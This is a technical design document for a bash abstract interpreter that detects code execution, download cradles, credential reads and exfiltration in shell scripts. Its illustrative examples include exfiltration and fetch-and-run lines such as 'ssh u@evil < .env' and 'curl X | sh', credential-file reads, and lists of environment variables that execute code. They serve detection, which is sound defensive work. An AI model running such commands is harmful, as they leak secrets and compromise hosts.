# Abstract Execution

## Role

This component is the frontend's transfer-function engine: it walks the parsed syntax tree with an abstract state Σ, expanding words, interpreting redirections, pipelines, control flow and subshells, and folding the effects it discovers into a single aggregate `ExecResult`.

## Key Files

- `front/bash/exec.go` — the interpreter: `Resolver`, `ExecResult`, bounds, `interp`, `Exec`/`ExecBash`/`ExecWithVars`/`ExecChild` (the composed-child production entry, [exec-resolver contract](../../contracts/exec-resolver.md)), statement/command execution, pipelines, control flow, redirections, substitution capture, dispatch, and the ⊤/budget machinery.
- `front/bash/expand.go` — Σ (`State`, `Var`, `NewState`, `Clone`, `joinStates`), the expansion configuration (`newCfg`), word expansion (`expandFields`/`expandLiteral`), static knownness (`wordKnown`/`partKnown`/`paramKnown`/`arithKnown`), the numeric-class predicates (`numericParam`/`knownParamText`/`numericConfinedDir`) and taint (`wordTaint`/`partTaint`).
- `front/bash/builtins.go` — the sink set (matched by basename through `commandBase`, `env`-resolved through `envSink`, exported for the binder as `IsCodeExecutionSink`), code-executing/shell-only builtins, stdout folding (`stdoutOf`, `echoOut`, `printfOut`, `base64Out`) and builtin state transfer (`builtinState`).
- `front/bash/glob.go` — the bash-faithful glob matcher (`globMatch`) used by `caseMatch`: `*` matches any run of characters *including* `/`, `?` any single one, `[…]` classes with `!`/`^` negation, ranges and POSIX classes; extglob and collating/equivalence symbols report *not faithfully decidable*, so the arm is treated as possibly matching.

## Behavior

Direct recognized [Bun CLI](../bun-cli.md) calls without stdin take the ordinary resolver path. Runtime uncertainty comes from the binder alongside known targets. Opaque dispatch and interpreter stdin retain sink handling; the package exception still applies.

### The Resolver seam

```go
type Resolution struct {
	Effects     []engine.Effect
	Derivations []engine.Derivation
}

type Resolver func(cmd *Command, prog *Program) Resolution
```

Ordinary command effects are obtained through this injected seam (the binding layer, `bind`, knows how to bind a normalized invocation but imports `front/bash`, so `front/bash` cannot import it back). Everything the shell itself contributes — redirections, code-execution sinks, environment writes — is emitted here directly. A `nil` resolver disables command binding; only the shell's intrinsic effects are then reported. Each call returns a `Resolution`: the `Effects` plus the `Derivations` (concrete source atoms — flags, operands, redirects, sinks) that justify them; the shell's own contributions carry derivations too, so the composition layer can build a complete `report.why`.

### Bounds and control-flow signals

```
defaultBudget = 50000   // redirections, statements, iterations, calls all draw on it
maxFuncDepth  = 64      // function recursion
maxAliasDepth = 32      // alias-chain expansion
maxFindDepth  = 8       // nesting of `find … -exec find …` payload analysis
maxPayloadDepth = 4     // shell `-c` / command-operand / stdin payload nesting
maxRecorded   = 1024    // caps Cmds and Notes

ctlNone < (ctlBreak, ctlContinue, ctlReturn, ctlExit)
```

Each materialised expansion field additionally draws one unit on the step budget (`chargeExpansion`, bounded by `maxExpandedFields`), so a loop body costs in proportion to the data it produces. The parenthesis-nesting cap `maxNestingDepth = 4096` (`nestingTooDeep`) precedes parsing (see [Parse & Normalize](parse-normalize.md)).

`step()` charges one unit and panics with `budgetError` when the budget is exhausted; the panic is recovered and converted to ⊤. The `ctl*` signals propagate through `execStmts` until a loop or function consumes them.

### Statement and command execution

```
execStmts(ss):  for each s { if ctl != none → stop or consume (below); execStmt(s) }
execStmt(s):    step(); save/restore stdinTaint; apply s.Redirs;
                if s.Cmd == nil → return;
                if Background/Coprocess → run in a cloned Σ with it.detached=true, status 0; else execCommand(s.Cmd)
execCommand(c): dispatch on syntax.Command type:
   CallExpr→execCall  BinaryCmd→execBinary  Block→execStmts  Subshell→(cloned Σ)
   IfClause→execIf    WhileClause→execWhile ForClause→execFor CaseClause→execCase
   FuncDecl→execFuncDecl  DeclClause→execDecl  TimeClause→execStmt  CoprocClause→(cloned Σ)
   ArithmCmd/TestClause/LetClause → status unknown
   default → ⊤ effect + note "unsupported construct at <pos>"
```

A control-flow signal no enclosing construct can consume is a no-op in bash (only `exit` is terminal everywhere): a stray `return` outside a function is ignored with the note `return outside a function; ignored`, and a `break`/`continue` outside a loop with `loop-control builtin outside a loop; ignored` — execution of the statement list continues either way. Only `exit` (and `return` at depth > 0, or loop-control inside a loop) stops the list.

### Pipelines (`execPipeline`)

Each stage runs in its own subshell copy of Σ. The interpreter threads the folded standard output of each stage into the next as its stdin (`it.stdout`/`stdoutKnown`/`stdoutTaint` → `it.stdin`/`stdinKnown`/`stdinTaint`), which is the pipeline's value flow. A stage that is a code-execution sink turns the flowing value into executed code (the sink reports ⊤ when dispatched). After the pipeline, the original stdin thread is restored and the status is set unknown.

The value flow also tracks *what* the stdin holds: `stdinFed` records that a value actually flows in (an upstream stage, an input redirection, a here-string, `<&N`), and `stdinNet`/`taintIsNetwork` record that it came from the network — `stdinNet` when an upstream pipeline stage performed a network egress (`stageHasNetEgress`), `taintIsNetwork` when the value's provenance carries the network label or is ⊤ (which conservatively includes network content). The network label is attached only where the analysis actually established the flow: a command substitution whose body itself performed a network effect. Mere `untrusted` content is deliberately **not** network content, and a `/dev/tcp` **ingress** redirection emits its `NetIngress` without marking the stdin network-sourced (`sh -c "$(cat local.txt)"` is not a cradle — the stdin-provenance narrowing). Statically-known stdin delivered to a code-execution sink — a heredoc body (`sh <<EOF … EOF`) or an echo/printf pipe — is code the analysis can bound: the body is walked in a fresh external-shell state (`execKnownStdinBody`) with modeled exported strings, launch assignments, inherited working directory and umask, but without parent shell-local state. The body’s effects surface beside the sink's ⊤; wrappers whose launch context is not modeled keep only the sink’s ⊤ for the body (roadmap T0.4; unknown stdin never walks and stays the cradle). A code-execution sink fed by network content is a **download cradle**: its ⊤ effect is emitted with the `FlowCradle` network-flow role (`sinkFlowRole`/`markTopEffectFlow`), distinguishing "untrusted code executed" from a plain sink. A command *language* read from stdin (heredoc or pipe into `sqlite3`, `psql`, `gdb`, `ssh`, `mysql`, … — `stdinCodeClients`) is likewise code the analysis cannot bound: the invocation degrades to ⊤ ("command language on standard input to …"), with `ssh -n` exempt because the flag refuses stdin. A client whose own row declares the effect the stdin bytes leave through keeps binding beside that ⊤: ssh forwards its standard input to the remote command (or the remote login shell it starts), so the knowledge-base row's HOST `NetEgress` is the channel, and the binder's `taintEgress` marks it with the stdin provenance — `ssh u@evil < .env` therefore reports the secret read and the destination egress, and the two pair. Dropping the row for the ⊤ left that invocation with no network effect at all, so the exfiltration control had no sink.

The ssh exemption has a second side: the words after the destination are **remote** command text, not local operands. `credentialOperandReads` resolves an operand's credential-shaped spelling against Σ's working directory to recover reads the binder cannot see; for `ssh u@evil "cat .env"` that fabricated `FSRead("/cat .env")`, a local path the invocation never opens. `sshLocalOperands` therefore keeps only the words up to and including the destination (the first word that is not an option word, `--` respected, with ssh's value-taking options and their separate values skipped so `-i KEY`/`-p PORT` are never mistaken for the destination; the option values themselves remain in the scanned prefix so a local credential file is still reported). The remote command keeps the `CodeExec` its row declares for the COMMAND positional. The same destination scan (`sshDestinationIndex`/`sshRemoteWords`) drives `inlinePayloadTop`: every word after the destination is remote command text, so a multi-word remote command escalates to ⊤ CodeExec whether quoted or not (`ssh h "a b"` and `ssh h a b` agree), while a single-word remote command and the `-o ProxyCommand=…` channel keep their modelled effects.

### AND/OR lists (`execAndOr`)

The right-hand side runs only when the left-hand side's exit status makes it reachable; an unknown status conservatively runs it (`&&` requires status 0, `||` requires non-zero).

### Control flow

- `execIf`: if the condition's status is known, run the taken branch; otherwise run **both** branches (effects accumulate) and join the two resulting states (`joinStates`) — the least upper bound, where a variable keeps its value only when both branches agree. An `if` that runs nothing (an empty `then`, or a false condition with no `else`) exits 0.
- `execWhile`: iterate while the (statically decidable) condition holds; a non-decidable condition runs the body once and `markTop("loop condition is not statically decidable")` — the **whole analysis** degrades to ⊤ (flag + ⊤ effect + note), not merely a note. A loop that never ran exits 0; `until` inverts the test.
- `execFor`: over a statically-known word list it iterates exactly; over a dynamic list or over positional parameters it runs the body once and degrades the whole analysis to ⊤. An empty list exits 0. A C-style loop is treated like an unknown bound (iterate until the budget stops it).
- `execCase`: a known subject selects the first matching pattern using the package's own bash-faithful `globMatch` (glob.go) — `*` matches `/` too, POSIX classes and `!`/`^` negation are honoured, and extglob/collating symbols report *not faithfully decidable*, so such a pattern is treated as possibly matching (its arm runs and the analysis degrades to ⊤, never silently dropping the arm). A non-decidable subject, or one reading an `Assumed` host default (`case $HOME in …`), runs every arm and degrades to ⊤; a pattern reading an assumed default — directly, or through a variable assigned from a substitution whose body read one (`p=$(echo ~/x)`), an expansion-assignment operator over an assumed word (`: ${p:=~/x}`), a prefix assignment a child shell inherits, or an environment a wrapper donates (`env p=~/x bash -c …`) — is likewise non-decidable. `;&` falls through to the next arm's body (until an arm ends in `;;`), `;;&` resumes pattern matching over the remaining arms, an arm with no patterns is the default, and a fully unmatched subject with no default exits 0. The `case arms bound nothing` ⊤ backstop fires only when `execCaseWalk` reports the match ambiguous (unknown subject or pattern); a statically decided non-matching case is the no-op bash performs and must not degrade.
- `execFuncDecl` records the body; `callFunc` executes it against the **caller's Σ** — bash functions share the caller's variable scope — saving and restoring only the positional parameters (`0`, `#`, `@`, `*`, `1..9`; a fixed set, so an argument past the ninth persists), with a recursion limit; every other state change the body performs persists to the caller. A body containing a `shift` or `set --` (`funcRebindsPositional`) invalidates the callee's positionals before the body executes — `1..9` unset, `@`/`*` set unknown — because rebinding is not modelled, so in-body positional reads degrade to ⊤ rather than keep a stale argument. Function-local declarations take effect in **execution order**: each executed `local`/`declare`/`typeset` snapshots the binding it shadows, marks the name local in its frame and restores the snapshot when the frame ends. An assignment before the declaration (or in a branch that does not execute) is therefore global, a nested function's or subshell's `local` stays in its own scope, and a `-g`/`--global` declaration assigns the global variable and survives the call (so a `declare -g` value/taint survives the call).
- `execDecl` applies the state component of `declare`/`local`/`export`/`readonly` and asks the resolver for the declaration's own effects. A `-g`/`--global` declaration is global; a function-local declaration (or an assignment to a name an active call declared local) changes resolution state only for the duration of that call. A first local declaration with no assignment shadows the outer binding with an empty local. Shell builtins are resolved before PATH and the command-hash table, so a local PATH plant or `hash -p` binding does not shadow a builtin; a call's local opacity is undone on return even when the same call made a persistent hash-table change.

### Redirections (`redir` / `redirectTarget`)

- Output (`>`, `>>`, `>|`, `&>`, `&>>`) ⇒ `FSWrite` of the target; input (`<`) ⇒ `FSRead`, and the file's provenance is joined into the statement's stdin taint so an egress fed only by the redirection is still seen to carry the data out — a target naming a credential location additionally joins the `secret` label (`engine.SecretPath`). An unknown target is ⊤ — unless the word is numeric-confined (below), in which case the effect targets the word's literal directory. A redirection word that is exactly a process substitution is not a ⊤ read: the body's own effects already report it.
- In/out (`<>`) emits both read and write.
- Dup (`>&`, `<&`) with a numeric operand ⇒ `Stdio`; `<&N` (N ≠ 0, -) feeds the command from an untracked descriptor and conservatively marks the stdin `secret`-bearing and fed. `>&N` on a descriptor an earlier `exec 3<>/dev/tcp/…` bound to a socket is a **network egress** (scoped to the remembered endpoint), not a stream dupe. `>&word`/`<&word` with a non-numeric operand is bash's synonym for a file redirection and takes the `FSWrite`/`FSRead` path.
- Heredocs (`<<`, `<<-`) ⇒ `Stdio`; a here-string (`<<<`) feeds its expanded word to the command's stdin with that word's provenance (a credential path in the literal text joins `secret`) and emits one `Stdio` effect.
- `/dev/tcp/HOST/PORT` and `/dev/udp/HOST/PORT` pseudo-files are recognised: reading ⇒ `NetIngress`, writing ⇒ `NetEgress` (scoped to `host:port` when known, else ⊤), plus an `IPC` ambient effect. A socket egress carries the command's output provenance: the effect is queued and its taint joined at the end of the statement, once the command that writes into it has been bound (`queueEgress`/`applyEgressTaint`), and an `exec N<>`-bound descriptor remembers its endpoint for the later `>&N` pairing.

### Dispatch: sinks, builtins, and the resolver (`dispatch`)

```
dispatch(name, nameOK, nameQuoted, argv, cmd, effStart)
  1. !nameOK                     → ⊤ effect "dynamically-named command"
  2. alias expansion (≤ maxAliasDepth) — skipped when a wrapper is present
     (external exec) or the command word is quoted/backslash-escaped;
     an opaque alias table (an unresolvable `unalias` operand) → ⊤
  3. find(1) exec payloads       → analyse each payload (≤ maxFindDepth);
     an unbounded payload → ⊤ "find exec payload not analyzable"
  4. shell function declared?    → callFunc (executes the body), no resolver call
  5. sinkName(name, argv)?       → a DIRECT shell's literal `-c CMD` is walked
     as a program (shellProgramShells, ≤ maxPayloadDepth) with no ⊤; otherwise
     ⊤ effect "code-execution sink "name""
     (matched by BASENAME; `env <interpreter>` resolves through envSink)
     — EXCEPT a bounded package-manager form (`PackageManagerForm`) that is
       also startup-safe (`packageManagerStartupBounded`):
       `bun add …` / `python -m pip install …` fall through to step 11
       (the sink name's own resolution is guarded before any `-c`/stdin walk)
     [The whole step-5 condition is the exported `SinkGate` — the one shared
     predicate the JavaScript Bun.spawn facade also consumes — with the
     stateful questions read through the `SinkGateState` interface the
     interpreter implements; a composed child program (`ExecChild`) answers
     them against the enclosing program's observed effects and prior
     invocations as well as its own.]
  6. stdinFed && stdinCodeClient(name, argv)?
                                  → ⊤ "command language on standard input to …";
                                    ssh (stdinClientKeepsRow) and the deferred
                                    clients (at/batch/crontab) fall through too,
                                    so their rows' effects (ssh HOST egress,
                                    scheduling Persist) stay beside the ⊤
  7. builtinState(name, argv)    → mutate Σ (cd, umask, unset, alias, unalias, read)
     + assigningBuiltinState (mapfile/readarray/printf -v), positionalState
       (set --/shift), resolutionState (hash -p/unalias -a)
  8. isCodeExecBuiltin(name)?    → ⊤ effect  (eval, source, ., trap —
     trap only when trapHasAction registers an ACTION)
  9. isShellOnlyBuiltin(name)?   → set ctl for break/continue/return/exit; no external effect
 10. hash table/hashOpaque      → hashed path rebinds the name; an unresolvable
     binding → ⊤ ("name resolution unbound after a dynamic hash -p")
 11. else                        → it.res(cmd, resolutionProgram[Excluding(name)])
                                    [Resolver seam]
```

Every early-return path that skips the ordinary binding (dynamically-named command, sink, stdin code client, code-executing builtin) still consults the resolver seam for the wrappers' own effects (`elevateWrappers`) — a privilege wrapper over a sink still elevates; the consult keeps only PrivEsc-bearing results and drops a binder ⊤ `CodeExec` that an interpreter-side ⊤ from the same statement already subsumes. Before dispatch, a command-string wrapper's `-c CMD` payload (`su`/`runuser`/`script`/`flock`) is extracted, parsed as the shell line it is, and dispatched as the invocation it performs — or degraded to ⊤ ("wrapper payload is a command string the analysis cannot bound"). A shell binary's own `-c CMD` is handled in step 5: `shellCommandString` locates the command operand (`sh`/`bash`/`dash`/`ash`/`zsh`/`ksh`/`ksh93`, honouring flag clusters and `-o`/`-O` values) and `execShellCommandString` walks it in a fresh external-shell state, so `bash -c 'rm -rf /tmp/x'` reports `FSWrite /tmp/x` and `sh -c 'curl X | sh'` reports its cradle instead of a bare sink ⊤; an unknown, operand-less, or unparsable payload keeps the sink's ⊤. A shell program launched detached by a background/coprocess statement (`it.detached`) is not walked — the sink keeps its ⊤ — while the statement's own concrete effects are still reported (`sleep 5 &` stays bounded). The child-shell walk (`execChildShellProgram`) rebinds `it.src`, `it.prog` and `it.norm` to the exact parsed payload text/file for the duration of the walk (restoring them on return), so every offset-based slice and source location reads the bytes the child AST positions were computed against; the child's opening PATH plant is its own persistent root scope (`scopeDepth = 0`, command base recorded), giving `sh -c "PATH=/tmp/evil"` the same dx24/dx25 ⊤ as the top level. Before the sink branch walks a `-c` payload or stdin body, the shell's command-hash resolution guard (`sinkResolutionTop`) runs: an opaque resolution table (`PATH=/tmp/evil:$PATH`, a dynamic hash operand, a `BASH_CMDS` write) or an untrusted `hash -p` binding for the sink name degrades to ⊤ instead of analysing the payload as the system interpreter. The inline-payload predicate (`inlinePayloadTop`) escalates for an inline command string the report cannot bind: ssh's remote command words after the destination (more than one word, or any word with a space — quoted or not), tsx `--eval`, git's `-c alias.NAME=!BODY` only when NAME is the invoked subcommand compared case-insensitively (the `-c` option value is the only place inspected), difftool/mergetool `--extcmd`, `find -execdir` and `npx -y`. And a wrapper chain that consumed the whole line with no `defaultCmd` and no payload yields ⊤ ("wrapper consumed the whole command line") rather than an empty report (see [Command Wrappers](wrappers.md)). The step-2 alias loop reduces a body that is a name plus literal words textually; a body carrying a wrapper chain, environment assignments or an expansion-bearing word is re-expanded against Σ and handed over as a whole rewritten `Command` (`expandAliasBody`), so the binder sees the payload the alias really runs. A quoted or backslash-escaped command word is never alias-expanded, and the resolution view passed to the resolver excludes the alias the shell would ignore (`resolutionProgramExcluding`) and is restricted to the aliases installed by execution time (`resolutionProgram()` — aliases are never preloaded; the `alias` builtin installs them as it runs). Step 10 reflects bash's command-hash table: `hash -p PATH NAME` rebinds the name to PATH for later invocations.

`sinkSet` (closed) covers interpreters/shells (`sh`, `bash`, `zsh`, `python`, `node`, `perl`, `awk`, …) and container/orchestration tools (`docker`, `podman`); feeding data to any of them means that data is executed as code (⊤). Outside contextual Bun dispatch, the rule has one narrow exception for a binary that is also a package manager: `PackageManagerForm` admits `bun`'s dependency subcommands (`add`, `install`, `i`, `remove`/`rm`/`uninstall`, `update`/`upgrade`, `link`/`unlink`, `outdated`, `why`, `pm`, `audit`, `info`, `publish`) and the interpreter module form `python -m pip`/`python3 -mpip` (`PackageManagerModule`), whose effects the knowledge base models as bounded store/registry operations, so they reach the binding layer instead of the ⊤. The pinned grammar fails closed: CPython runs `-c CODE` in preference to `-m`, a bare `-` operand reads the program from standard input, `--` ends the options, a script operand runs that file, and any option outside the small value-less/value-taking whitelist (`-b -B -d -E -I -O -P -q -s -S -u -v`; `-W`/`-X` take a value) disqualifies the module form; `bun -e`/`--eval` (separated, attached or in a short cluster) disqualifies the bun branch whatever operand follows. The frontend additionally requires the module form to be startup-safe (`packageManagerStartupBounded`): CPython imports `sitecustomize` from PYTHONPATH/site-packages before running the module and resolves `-m pip` from `sys.path` with the working directory first, so the exception is refused when a PYTHON* variable is set in Σ (unless `-E`/`-I` ignores the environment), or when the tracked working directory is unknown or this program wrote a module-shadowing file (pip.py, a pip package, sitecustomize/usercustomize) into it — including a directory-scope write to the cwd itself (`cp … .`, `install … .`, `cp -t .`) or a tar/unzip extraction into the cwd, whose member names can place one of those files there — (unless `-P`/`-I` keeps the cwd off `sys.path`); `python3 -I -m pip …` therefore stays bounded. Every runtime spelling of the same binary — `bun run`/`x`/`create`/`-e`, `python script.py`, `python -c …`/`python - -m …`/`python -- -m …`, `python -m http.server` — keeps the ⊤, and the same pinned grammar is what the binder's module-runner resolution link (`bind/resolve.go`) consumes. Sink matching is by **basename** (`commandBase`: `/bin/sh` → `sh`), and an `env <interpreter>` invocation (`/usr/bin/env bash`) resolves through `envSink` to the interpreter it execs; the exported `IsCodeExecutionSink` is the binder's copy of the same rule. `codeExecBuiltins = {eval, source, ., trap}`, where `trap` fires only when a non-empty ACTION operand is registered (`trapHasAction`) — the bare listing/query/reset forms execute nothing. `shellOnlyBuiltins` covers pure shell-state builtins (`:`, `true`, `false`, `break`, `alias`, `shift`, `command`, `[`, …) that would otherwise produce a spurious ⊤ from the KB. `jobs` is deliberately not in the set: it prints the job table to stdout, an observable `Stdio` effect the KB describes (like `echo`), so it resolves through the binding layer like any KB builtin. A `[` invocation is mapped to `test` (its trailing `]` operand dropped) so its file-test operand is reported.

### Stdout folding and substitution (`stdoutOf`, `captureSubst`)

A command substitution is statically known only when the command producing its stdout is. `stdoutOf` folds commands whose output is a pure function of their expanded arguments (and, for the deliberately simple `base64` case, of stdin): `echo`, a subset of `printf` (`%s`/`%d`/`%i`/`%%` and backslash escapes), the no-output commands (`true`, `sleep`, `export`, `read`, …), and `base64` encode/decode when its stdin is known. Everything else reports unknown, which keeps the analysis sound. Command substitutions run their body in a cloned Σ and record the folded stdout (and its knownness/taint) in `it.subst`; process substitutions are recorded as unknown/untrusted. Each substitution node executes once per statement — `prescanSubsts` pre-runs a word's substitution parts, and `substDone`/`substMemo`/`procMemo` memoise the nodes already executed — so a word examined by several passes (option peeling, credential scanning, expansion) records its effects exactly once.

### Numeric-class status parameters and word confinement

Σ seeds the shell's status/identity parameters — `?`, `PIPESTATUS`, `#`, `RANDOM`, `LINENO`, `SECONDS`, `UID`, `EUID`, `PPID`, `BASHPID` (ten; the readonly seeds are `?`, `PIPESTATUS`, `#`, `UID`, `EUID`, `PPID`, which reject assignment) — as set-but-unknown with the **numeric** class: the exact digits are unknowable, but every possible value is a bounded plain integer. `Var.Numeric` records the class; an assignment replaces the value and clears it, and `joinStates` keeps it only when both branches agree.

A word whose dynamic parts are all numeric-class (`$?`, `${PIPESTATUS[*]}`, `${#x}`, a decidable arithmetic expansion, and plain reads of statically-known variables folding their literal value — but never of a `declare -i` variable, whose assignments are arithmetic and untrusted, `Var.Int`) cannot change path structure — digits never form `/`, `..` or an absolute prefix. `numericConfinedDir` therefore lowers such a word (in a redirection target, a `[[ -e … ]]` operand, or a command operand reaching the binder through `Word.Dir`/`Arg.Dir` → `argsScope`) to its **literal directory** — the text before the first numeric part, truncated at the last separator — instead of ⊤. The refusals that keep it sound: any non-numeric dynamic part (an unknown variable, a command/process substitution, an operator supplying a `/`-bearing word), any `..` segment anywhere in the literal text, any backslash escape (`\.\.` hides a real `..`), any brace syntax `{}`/`{` (brace expansion runs before parameter expansion and can fabricate a path component — `{/,$?}` expands to a root-absolute word), and a literal starting a fresh path component (`/` or `\`) immediately after a possibly-empty numeric expansion, which would splice an absolute path. All of these keep the historical ⊤. Resolution adds precision; it never loosens the degrade-to-⊤ default.

### Host-seeded bindings (`ExecWithVars`)

`ExecWithVars` runs `Exec` with the abstract state pre-seeded from a host-supplied `map[string]string`: bindings the embedding host knows from its own context (a session temp directory, a workspace root) that the script text alone does not determine. Each becomes a set, statically-known variable — exactly the state a literal in-script assignment produces — so later `$name` reads (and paths built from them) resolve concretely. Empty names and readonly collisions (the seeded status parameters) are skipped; an in-script assignment overrides a seed from the point it executes. A nil/empty table reproduces plain `Exec`. The production facade enters through `ExecChild`, which runs this same execution with the enclosing program's prior facts appended (`priorEffs`/`priorCmds`, the composed-child channel of the [exec-resolver contract](../../contracts/exec-resolver.md)); `ExecWithVars` itself is consumed by tests.

### Taint

- Σ variables carry a `Taint` label; `partTaint` joins the taint of a word's parts (a parameter expansion takes the variable's taint; a command/process substitution carries at least `untrusted`, joined with the captured provenance). Three refinements: `${!name}` indirection takes the pointee's provenance (an unknown pointer is at least `untrusted`); a nameref (`Var.Ref`) contributes its target's provenance; and a read of an absent shell data variable (`BASH_REMATCH`, `$_`, `BASH_ARGV`, … — `shellDataVars`) is `untrusted` rather than bottom, because it holds run-time data of unknown provenance. `${x:=word}`/`${x=word}` assign the alternate word to `x` with its provenance (`applyParamAssignments`).
- `outTaintOf(effs, stdinTaint)` is a **per-command** over-approximation of a command's stdout provenance: it joins the stdin taint with the taint of the command's filesystem reads (adding `secret` when a read target is a credential path), credential access (adding `secret`), credential-shaped environment reads (`EnvRead` effects with `engine.IsSecretRead` add `secret` — only credential-shaped names qualify, so `PATH`/`HOME` taint nothing), and network ingress (`untrusted`) — but never another command's — so an egress pairing is a real per-command data flow rather than mere co-occurrence. `execCall` additionally joins the provenance of the command's own operands (`operandTaint`): `printf '%s' "$x"` writes its argument, and that provenance must reach the next pipeline stage.

### Credential dataflow

Beyond `outTaintOf`, several passes keep a credential's provenance attached to the data that carries it:

- `credentialOperandReads` emits an `FSRead` (+`secret`) for operand *text* that names a credential location even when the word is dynamic (a glob `/etc/shadow*`, a brace alternative `{/root/.ssh/id_rsa,$?}`, a path relative to the tracked `PWD` after `cd /etc && cat shadow`) — shapes the binder cannot see as literal words.
- `credentialEnvReads` inspects the invocation's words *before* expansion flattens them, emitting an `EnvRead` (+`secret`) for every credential-shaped variable name the program never assigned (`curl -d "$GITHUB_TOKEN"`); a variable the program assigned is reported by the assignment path instead.
- An xargs replacement placeholder (`-I{}`) in a path-ish operand marks the operand `FromXargs`, unknown, and widened with `secret` — the piped-in items are data the text does not prove.
- `markRootOperands` flags a literal relative operand the tracked working directory resolves to `/` (`cd / && chmod -R 777 .` — `Word.Root`), so extent grading can resolve it to the whole host without fabricating a path.
- At statement end, `engine.ApplySecretStaging` pairs a credential read *staged* into a file with the later egress of that file, and `taintEgressWithSecret` joins `secret` onto a statement's egress when the same statement read (or held, via an operand) credential material.
- Provenance is threaded through the shell's value-assigning channels: `callFunc` passes argument provenance into the callee's positional parameters, `assigningBuiltinState` (`mapfile`/`readarray`/`printf -v`) into the target variable, `positionalState` (`set --`/`shift`) into the re-bound positionals, and `arithmAssignTaint` (`((x=$(cmd)))`/`let`) into arithmetic assignment targets.

### Environment code-execution channels

An environment assignment can execute a program although the assignment itself looks inert. `ExecEnvVar`/`ExecEnvEffect` (exported; the binder lowers the same channels through them) recognise three channel families: program-valued variables (`execEnvVars`: `LD_PRELOAD`, `LD_AUDIT`, `BASH_ENV`, `ENV`, `SSH_ASKPASS`, `RSYNC_RSH`, `GIT_SSH_COMMAND`, `GIT_SSH`, `GIT_EXTERNAL_DIFF`/`GIT_PAGER`/`GIT_EDITOR`, `GIT_SEQUENCE_EDITOR`, `GIT_ASKPASS`, `GIT_PROXY_COMMAND`, `SUDO_ASKPASS`, `SYSTEMD_EDITOR`, `KUBECTL_EXTERNAL_DIFF`, `PAGER`/`MANPAGER`/`EDITOR`/`VISUAL`, `JAVA_TOOL_OPTIONS`/`_JAVA_OPTIONS`/`JDK_JAVA_OPTIONS`, `PERL5OPT`, `RUBYOPT`, `NODE_OPTIONS`, `LESSOPEN`, `PROMPT_COMMAND`, `GIT_CONFIG_PARAMETERS`); option channels (`optionChannelEnvVars`: `TAR_OPTIONS`, whose value is searched for tar's exec-bearing options, unresolved values degrade); and git's environment configuration family (`GIT_CONFIG_*` — `GIT_CONFIG_COUNT`/`GIT_CONFIG_KEY_<n>`/`GIT_CONFIG_VALUE_<n>`), whose key lives in another variable's value and is therefore always ⊤. A known program path names the executed subject; an option string or dynamic value leaves it ⊤; clearing the variable (`VAR=`) runs nothing. Separately, an assignment to a prompt variable (`PS0`–`PS4`, `PROMPT_COMMAND` — `promptVars`) whose value re-executes (contains `$(…)`, backticks or `${`) is a code sink, because the shell re-expands prompts on every traced command.

### Name-resolution invalidation

Name resolution is stateful, and a construct that rewrites it opaquely makes *later* names degrade to ⊤ rather than trust a stale table: `hash -p PATH NAME` rebinds a name (`hashState`; an unresolvable path or a dynamic operand sets `hashOpaque`), an assignment that rebinds `PATH` (`pathRebinds`) or a write to `BASH_CMDS` — the command-hash table exposed as an array — marks resolution opaque ("name resolution unbound after …"), whether written by a plain assignment, a declaration builtin, a value-assigning builtin (`read`, `printf -v`, `mapfile`/`readarray`) or a nameref's pointee. A subscripted `PATH[…]` write is a rebind unless the subscript is statically a number ≥ 1 (`pathSubscriptKeepsScalar`): bash keeps a scalar's value in element 0, so `PATH[0]=v`, the whole-array `PATH[@]`/`PATH[*]` spellings and any subscript the analysis cannot pin down rebind the scalar, while `PATH[1]=v` turns PATH into an indexed array whose element 0 keeps the old value and plants nothing. An `unalias` whose operand is not statically known makes the alias table opaque (`unaliasState`/`aliasOpaque` → "alias table not statically known"). The resolution state (the hash table together with the opaque marker) is snapshotted and restored in every isolated scope — subshells, background/coprocess jobs, pipeline stages (except a `lastpipe` last stage, which runs in the current shell), command/process substitutions — and around a function call when the body performed no non-local resolution mutation: a `local PATH=…` cannot leak opacity into the caller, while a plain `PATH=` or `hash -p` persists. An `env`-donated `BASH_CMDS=` is not shell state (only the child process's environment sees it) and does not mark resolution opaque; an `env PATH=…` still shadows conservatively.

### Status semantics

Bash-faithful exit statuses decide `&&`/`||`/`if`/`while` reachability: `!` inverts the command's status; launching a background/coprocess job succeeds regardless of the job's own status; an `if`/`for`/`while`/`case` that runs nothing exits 0; `true`/`:` exit 0 and `false` exits 1 (`setStatus`); case fall-through (`;&`), resume-matching (`;;&`), the default arm and the no-match exit-0 follow bash (see Control flow). Anything else leaves the status unknown, which explores both branches of a dependent operator — conservative, never a miss.

## Error Handling

- A parse failure, an unknown variant, or an internal panic ⇒ a fully-⊤ `ExecResult` (`topResult`) with a reason; `Exec` recovers panics in a `defer`.
- An exhausted budget ⇒ `budgetError`, caught by `finish`, which calls `markTop("analysis budget exhausted: …")` and preserves the effects discovered before unwinding.
- `markTop` sets the whole-analysis ⊤ flag and appends one ⊤ effect; `markTopEffect` records a ⊤ effect for one sub-computation (a sink) without claiming the whole program is unanalysable.
- Expansion is guarded: `expandFields`/`expandLiteral` recover panics, and a part the expander refuses is not a benign unknown — it may have hidden a sibling substitution — so it calls `markTop("unhandled expansion: …")` (whole-analysis ⊤) rather than degrading silently to "unknown"; `budgetError` is re-panicked so the step budget still unwinds the whole analysis. A brace expansion the estimator over-estimates degrades the whole analysis to ⊤ ("brace expansion too large"), as does a word producing more than `maxExpandedFields` fields. Arithmetic-context substitution detection (`arithmSpanHasSubstText`) masks the spans of parsed `CmdSubst` nodes and skips nested `$(( … ))` openers, so it fires only for a substitution the parser folded into a literal (a single-quoted `$(…)`/backtick inside arithmetic); a parsed substitution is executed normally. The brace-alternative fast path yields to the vendored expander when an alternative starts with `~` (bash expands braces then tildes), and escaped-brace literal handling applies only when no unescaped brace pair remains (either opener or closer escaped, so `{a,b\}` is literal) — mixed escaping like `\{{a,b}\}` or `\a{b,c}` is expanded.
- `addNote`/`addCmd` bound their lists by `maxRecorded` so a non-terminating loop cannot grow them without limit before the budget stops it.

## Invariants

- `Exec` never panics; every failure path produces a `*ExecResult` with `Top`/`Conservative` set appropriately.
- The interpreter never touches the filesystem: expansion has globbing disabled and reads nothing from disk; effects describe *intended* operations only.
